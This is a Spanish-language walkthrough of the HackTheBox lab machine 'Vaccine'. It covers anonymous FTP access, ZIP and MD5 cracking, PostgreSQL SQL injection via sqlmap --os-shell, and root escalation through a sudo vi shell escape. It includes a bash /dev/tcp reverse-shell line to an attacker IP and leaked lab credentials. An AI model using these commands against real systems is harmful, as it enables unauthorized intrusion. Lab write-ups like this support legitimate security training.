---
tags: [htb, starting-point, tier2, writeup]
platform: HackTheBox
tier: Starting Point - Tier 2
maquina: Vaccine
os: Linux (Ubuntu)
dificultad: Easy
ip: 10.129.219.106
fecha: 2026-08-02
---

# Vaccine — HTB Starting Point (Tier 2)

## Resumen

Máquina Linux (Ubuntu) que expone FTP, SSH y HTTP. El punto de entrada es un login FTP anónimo que filtra un backup cifrado del sitio web. Al crackear el ZIP y el hash MD5 que contiene, se obtienen credenciales de administrador para un panel web vulnerable a **SQL injection** (PostgreSQL) en el parámetro `search`. Se abusa de la inyección con `sqlmap` (`--os-shell`, vía `COPY ... FROM PROGRAM ...`) para lograr ejecución remota de comandos y una reverse shell. Como vía alternativa/persistente se reutilizan credenciales de PostgreSQL encontradas en el código fuente para acceder por SSH y escalar privilegios abusando de una regla de `sudo` sobre `vi` (GTFOBins).

---

## 1. Reconocimiento

```bash
sudo nmap -sS -sCV -Pn --min-rate 5000 -p- --open -n -vvv --reason 10.129.219.106 -oN scan.nmap
```

| Puerto | Servicio | Versión |
|--------|----------|---------|
| 21/tcp | FTP | vsftpd 3.0.3 — **login anónimo permitido** |
| 22/tcp | SSH | OpenSSH 8.0p1 (Ubuntu) |
| 80/tcp | HTTP | Apache 2.4.41 (Ubuntu) — título "MegaCorp Login" |

El servicio FTP anuncia un archivo disponible para el usuario anónimo:

```
-rwxr-xr-x    1 0        0            2533 Apr 13  2021 backup.zip
```

---

## 2. Enumeración FTP

```bash
ftp 10.129.219.106
Name: anonymous
Password: (vacío)
230 Login successful.

ftp> get backup.zip
ftp> exit
```

Se descarga `backup.zip`, protegido con contraseña.

---

## 3. Crackeo del ZIP

Extracción del hash con `zip2john`:

```bash
zip2john backup.zip > hashBackup
john hashBackup --wordlist=rockyou.txt
```

> Nota: la primera invocación de `john` falló con *"Cannot find John home"* por ser una compilación jumbo desde código fuente invocada sin path completo; se resolvió con un alias apuntando al binario real.

Resultado:

```
741852963        (backup.zip)
```

Contraseña del ZIP: **`741852963`**

```bash
unzip backup.zip
# -> index.php, style.css
```

---

## 4. Análisis del código fuente y crackeo del hash MD5

Dentro de `index.php` se encuentra la lógica de login:

```php
if(isset($_POST['username']) && isset($_POST['password'])) {
    if($_POST['username'] === 'admin' && md5($_POST['password']) === "2cb42f8734ea607eefed3b70af13bbd3") {
```

Se crackea el hash MD5 con hashcat:

```bash
hashcat -a 0 -m 0 '2cb42f8734ea607eefed3b70af13bbd3' rockyou.txt
hashcat -a 0 -m 0 '2cb42f8734ea607eefed3b70af13bbd3' rockyou.txt --show
```

```
2cb42f8734ea607eefed3b70af13bbd3:qwerty789
```

**Credenciales de administrador:** `admin` / `qwerty789`

---

## 5. Explotación — SQL Injection (dashboard.php)

Con las credenciales se accede al panel (`dashboard.php`), que expone un parámetro `search` vulnerable a inyección SQL sobre backend **PostgreSQL**.

```bash
sqlmap 'http://10.129.219.106/dashboard.php?search=a' \
  --compressed \
  -H 'Cookie: PHPSESSID=11s61bhmrrs5dofggk838jvv2e' \
  --os-shell
```

`sqlmap` confirma varios vectores de inyección sobre el parámetro `search`:

- **Boolean-based blind** (CAST)
- **Error-based**
- **Stacked queries** (`SELECT PG_SLEEP(5)`)
- **Time-based blind**

El usuario de base de datos es DBA, por lo que `sqlmap` logra ejecución de comandos abusando de `COPY ... FROM PROGRAM ...`:

```
os-shell> printf <payload_base64> | base64 -d | bash
```

El payload despliega una reverse shell (`bash -i >& /dev/tcp/10.10.15.116/4444 0>&1`), capturada con Penelope, obteniendo sesión **root** directa:

```
[+] [New Reverse Shell] => vaccine 10.129.219.106 Linux-x86_64 root(0)
root@vaccine:~# cat root.txt
[redactado]
```

---

## 6. Vía alternativa / persistencia — Credenciales reutilizadas + GTFOBins (vi)

Dado que una reverse shell obtenida vía inyección SQL puede caerse en cualquier momento, se documenta un camino estable adicional reutilizando credenciales encontradas en el propio código fuente de la app (`/var/www/html/dashboard.php`):

```php
$conn = pg_connect("host=localhost port=5432 dbname=carsdb user=postgres password=P@s5w0rd!");
```

**Credenciales PostgreSQL:** `postgres` / `P@s5w0rd!`

Acceso directo por SSH con el mismo usuario del sistema:

```bash
ssh postgres@10.129.219.106
# password: P@s5w0rd!
```

Enumeración de privilegios sudo:

```bash
postgres@vaccine:~$ sudo -l
User postgres may run the following commands on vaccine:
    (ALL) /bin/vi /etc/postgresql/11/main/pg_hba.conf
```

Solo se permite ejecutar `vi` sobre ese archivo puntual, por lo que la técnica clásica de GTFOBins (`sudo vi -c ':!/bin/sh' /dev/null`) es rechazada por no coincidir con la regla exacta de `sudoers`. Se sortea abriendo el archivo permitido y usando comandos internos de `vi` para invocar una shell:

```bash
sudo /bin/vi /etc/postgresql/11/main/pg_hba.conf
```

Dentro del editor:

```
:set shell=/bin/sh
:shell
```

Esto genera una shell interactiva como **root**, confirmando una segunda ruta de escalada de privilegios basada en el abuso de `sudo` sobre `vi` ([GTFOBins - vi](https://gtfobins.github.io/gtfobins/vi/#sudo)).

---

## 7. Flags


Las flags no se publican: son la prueba de resolución de la máquina y compartirlas va contra las reglas de la plataforma.


## 8. Resumen de la cadena de ataque

1. FTP anónimo → `backup.zip` (protegido con contraseña)
2. `zip2john` + `john` (rockyou.txt) → contraseña del ZIP `741852963`
3. Dentro del ZIP: `index.php` con hash MD5 de la contraseña de admin
4. `hashcat` → contraseña admin `qwerty789`
5. Login en `dashboard.php` → SQLi (PostgreSQL) en parámetro `search`
6. `sqlmap --os-shell` (`COPY ... FROM PROGRAM ...`) → RCE → reverse shell root
7. Credenciales de PostgreSQL en el código fuente → SSH como `postgres`
8. `sudo -l` → `/bin/vi` sobre `pg_hba.conf` → escape con `:set shell=/bin/sh` + `:shell` → root (ruta alternativa/persistente)

---

## 9. Lecciones / técnicas clave

- Los backups accesibles vía FTP anónimo son un vector de fuga de credenciales y código fuente clásico.
- Reutilización de contraseñas entre capas (ZIP → hash de aplicación → base de datos → sistema operativo) es el hilo conductor de toda la cadena.
- `sqlmap --os-shell` contra PostgreSQL con usuario DBA puede lograr RCE vía `COPY FROM PROGRAM` sin necesitar `xp_cmdshell` (equivalente MSSQL) ni `INTO OUTFILE` (MySQL).
- Cuando una regla de `sudo` restringe argumentos exactos (como `sudo vi <archivo_fijo>`), GTFOBins sigue siendo viable ejecutando comandos internos del propio programa (`:set shell=`, `:shell`) en lugar del one-liner estándar con `-c`.
